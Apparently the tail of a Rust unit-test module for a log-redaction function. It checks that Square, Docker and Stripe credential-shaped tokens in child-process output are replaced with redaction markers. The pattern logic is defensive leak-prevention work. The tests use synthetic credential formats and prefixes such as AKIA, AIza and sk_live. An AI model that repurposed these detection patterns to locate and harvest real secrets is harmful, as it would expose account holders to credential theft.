                format!("[REDACTED:docker-token]{glued} z"),
                "{text}"
            );
        }
        // A prefix inside the minimum: the run is not a token of this shape.
        let square = [
            "sq0atp",
            "-abcdefghijklmnopq_AIzaSyAbCdEfGhIjKlMnOpQrStUvWxYz0123456",
        ]
        .concat();
        assert_eq!(final_mask(&square), square);
        let short = "dckr_pat_abcdghp_efghijklmnopqrstuvwxyz";
        assert_eq!(final_mask(short), short);
        // No prefix: as before.
        let token = ["sq0atp", "-abcdefghijklmnopqrstuv z"].concat();
        assert_eq!(final_mask(&token), "[REDACTED:square-token] z");
    }

    /// chela#512 r592a2 C1: a parsed line of a child's log has every string gated, so no
    /// field (a phase label, a nested value, a key) reaches a reader raw.
    #[test]
    fn p51_child_line_gates_every_string_of_the_line() {
        let line = br#"{"type":"phase_change","to":"build","label":"[REDACTED:square-token]SyAb",
            "deep":{"list":["ok","x [REDACTED:docker-token]"]},"[REDACTED:docker-token]k":1,"n":2}"#;
        let got = ChildLine::parse(line, "child-output").expect("json");
        assert_eq!(got.str("type"), Some("phase_change"));
        assert_eq!(got.str("label"), Some("[REDACTED:child-output]"));
        assert_eq!(got.value()["deep"]["list"][0], "ok");
        assert_eq!(got.value()["deep"]["list"][1], "[REDACTED:child-output]");
        assert_eq!(
            got.get("[REDACTED:child-output]"),
            Some(&serde_json::json!(1))
        );
        assert_eq!(got.get("n"), Some(&serde_json::json!(2)));
        #[derive(serde::Deserialize)]
        struct Phase {
            label: String,
        }
        let typed = got.typed::<Phase>().expect("typed");
        assert_eq!(typed.label, "[REDACTED:child-output]");
        assert!(ChildLine::parse(b"not json", "c").is_none());
    }

    #[test]
    fn p51_final_mask_masks_each_shape_from_its_minimum() {
        for (token, label) in [
            (square("atp", 22), "square-token"),
            (square("csp", 22), "square-token"),
            (square("csp", 43), "square-token"),
            (docker(20), "docker-token"),
            (docker(27), "docker-token"),
        ]
        .into_iter()
        .chain(["sk", "rk"].into_iter().flat_map(|kind| {
            ["live", "test"].into_iter().flat_map(move |env| {
                [24, 53, 247]
                    .into_iter()
                    .map(move |len| (format!("{kind}_{env}_{}", "A".repeat(len)), "stripe-key"))
            })
        })) {
            let m = format!("[REDACTED:{label}]");
            assert_eq!(final_mask(&format!("a {token}.b")), format!("a {m}.b"));
            // After a JSON escape too; glued to a word on the left it is part of that word.
            let json = format!("\\n{token}\\u200b\\\"{token}");
            assert_eq!(final_mask(&json), format!("\\n{m}\\u200b\\\"{m}"));
            assert_eq!(final_mask(&format!("x{token}")), format!("x{token}"));
            // A key glued to its end stays readable where a key separator follows.
            let glued = format!("{token}_password=v {token}Proxy-Authorization: v");
            assert_eq!(
                final_mask(&glued),
                format!("{m}_password=v {m}Proxy-Authorization: v")
            );
            // Back to back, both are masked.
            assert_eq!(
                final_mask(&format!("{token}{token}")).matches(&m).count(),
                2
            );
        }
        // Past the format's length a run is glued text.
        assert_eq!(
            final_mask(&format!("{}XYZ", square("atp", 22))),
            "[REDACTED:square-token]XYZ"
        );
        assert_eq!(
            final_mask(&format!("{}XY", docker(27))),
            "[REDACTED:docker-token]XY"
        );
        for short in [square("atp", 21), square("csp", 21), docker(19)] {
            assert_eq!(final_mask(&short), short);
        }
        for kind in ["sk", "rk"] {
            for env in ["test", "live"] {
                let short = format!("{kind}_{env}_{}", "A".repeat(23));
                assert_eq!(final_mask(&short), short);
            }
        }
        let long = format!("{}_live_{}tail", "sk", "Z".repeat(247));
        assert_eq!(final_mask(&long), "[REDACTED:stripe-key]tail");
        let name = ["sk", "_test_helper_name"].concat();
        assert_eq!(final_mask(&name), name);
        let glued = format!("{}_test_{}{}", "rk", "Z".repeat(24), docker(20));
        assert_eq!(
            final_mask(&glued),
            "[REDACTED:stripe-key][REDACTED:docker-token]"
        );
        let glued = format!("{}_test_{}AIzaSyAbCd", "rk", "Z".repeat(24));
        assert_eq!(final_mask(&glued), "[REDACTED:stripe-key]");
        let glued = format!("{}{}_test_{}", docker(20), "rk", "Z".repeat(24));
        assert_eq!(
            final_mask(&glued),
            "[REDACTED:docker-token][REDACTED:stripe-key]"
        );
    }

    #[test]
    fn p51_final_mask_covers_stripe_bodies_with_credential_prefixes() {
        let marker = "[REDACTED:stripe-key]";
        let first = format!("sk_test_{}", "B".repeat(24));
        for prefix in ["AKIA", "ASIA", "AIza"] {
            for offset in [1, 25] {
                let key = format!("rk_live_{}{prefix}{}", "Z".repeat(offset), "Y".repeat(24));
                assert_eq!(final_mask(&key), marker, "{prefix} at {offset}");
                assert_eq!(
                    final_mask(&format!(r#"{{"key":"{key}"}}"#)),
                    format!(r#"{{"key":"{marker}"}}"#)
                );
                assert_eq!(final_mask(&format!("{key}.")), format!("{marker}."));
                assert_eq!(
                    final_mask(&format!("{first}{key}")),
                    format!("{marker}{marker}")
                );
                let extended = format!("{key}_tail");
                let expected = if offset < 24 {
                    extended.clone()
                } else {
                    format!("{marker}{prefix}{}_tail", "Y".repeat(24))
                };
                assert_eq!(final_mask(&extended), expected);
            }
        }
        // A Stripe match that skips must not shorten the preceding Square mask.
        let square = format!("sq0csp-{}", "B".repeat(22));
        let extended = format!(
            "{square}rk_live_{}AKIA{}_tail",
            "Z".repeat(15),
            "Y".repeat(24)
        );
        assert_eq!(
            final_mask(&extended),
            format!("[REDACTED:square-token]ZZAKIA{}_tail", "Y".repeat(24))
        );
    }

    #[test]
    fn p51_final_mask_preserves_seeded_non_stripe_text() {
        for seed in [11_u32, 83, 1439] {
            let mut state = seed;
            let (mut text, mut expected) = (String::new(), String::new());
            for _ in 0..512 {
                state = state.wrapping_mul(1664525).wrapping_add(1013904223);
                let (part, shown) = match (state >> 16) % 6 {
                    0 => (square("atp", 22), "[REDACTED:square-token]".into()),
                    1 => (docker(27), "[REDACTED:docker-token]".into()),
                    n => {
                        let part = format!("{}_test_x_{state:x}", ["rk", "sk"][n as usize % 2]);
                        (part.clone(), part)
                    }
                };
                let gap = [" ", "\\n", "\\u200b", ";", "\n", " ไทย "][state as usize % 6];
                text.push_str(gap);
                text.push_str(&part);
                expected.push_str(gap);
                expected.push_str(&shown);
            }
            assert_eq!(final_mask(&text), expected);
        }
    }

    /// chela#512: no false positive on plain text, a marker is never touched, and a second
    /// call changes nothing (so a final write can never feed itself).
    #[test]
    fn p51_final_mask_only_replaces_token_bytes() {
        for plain in [
            "plain text, sq0 and dckr_pat_ and sq0atp- alone",
            "[REDACTED:auth] [REDACTED:github-token] [REDACTED:DB_PASS] ไทย 👨‍💻",
            "sq0atpZq7vK9mP2xTabcdefghijklmnop dckr-pat-Kv9wPq2RtZ7mXa4Lxyz",
        ] {
            assert!(
                matches!(final_mask(plain), std::borrow::Cow::Borrowed(_)),
                "{plain}"
            );
        }
        let text = format!("[REDACTED:auth]{} [REDACTED:x]", square("atp", 22));
        let once = final_mask(&text).into_owned();
        assert_eq!(once, "[REDACTED:auth][REDACTED:square-token] [REDACTED:x]");
        assert_eq!(final_mask(&once), once);
    }

    /// chela#512: the writer masks a formatted write at once and joins raw writes until flush.
    #[test]
    fn p51_final_mask_writer_joins_split_raw_writes() {
        use std::io::Write;
        let token = docker(24);
        let mut out = FinalMaskWriter::new(Vec::new());
        let (a, b) = token.split_at(9);
        out.write_all(a.as_bytes()).unwrap();
        out.write_all(b.as_bytes()).unwrap();
        out.flush().unwrap();
        writeln!(out, " {token}").unwrap();
        assert_eq!(
            String::from_utf8(out.inner.clone()).unwrap(),
            "[REDACTED:docker-token] [REDACTED:docker-token]\n"
        );
    }

    /// chela#512: linear: 1 MiB of near-misses and of tokens in a few ms each.
    #[test]
    fn p51_final_mask_is_linear() {
        let miss = "sq0atp-short dckr_pat_x ".repeat(1 << 15);
        let hit = format!("{} ", square("atp", 30)).repeat(1 << 15);
        let run = format!("x{}", docker(27).repeat(1 << 15));
        let glued = docker(27).repeat(1 << 15);
        let names = ["sk", "_test_helper_name rk", "_test_other_name "]
            .concat()
            .repeat(1 << 15);
        for text in [miss, hit, run, glued, names] {
            let t0 = std::time::Instant::now();
            std::hint::black_box(final_mask(&text));
            assert!(
                t0.elapsed() < std::time::Duration::from_secs(2),
                "{:?}",
                t0.elapsed()
            );
        }
    }
}
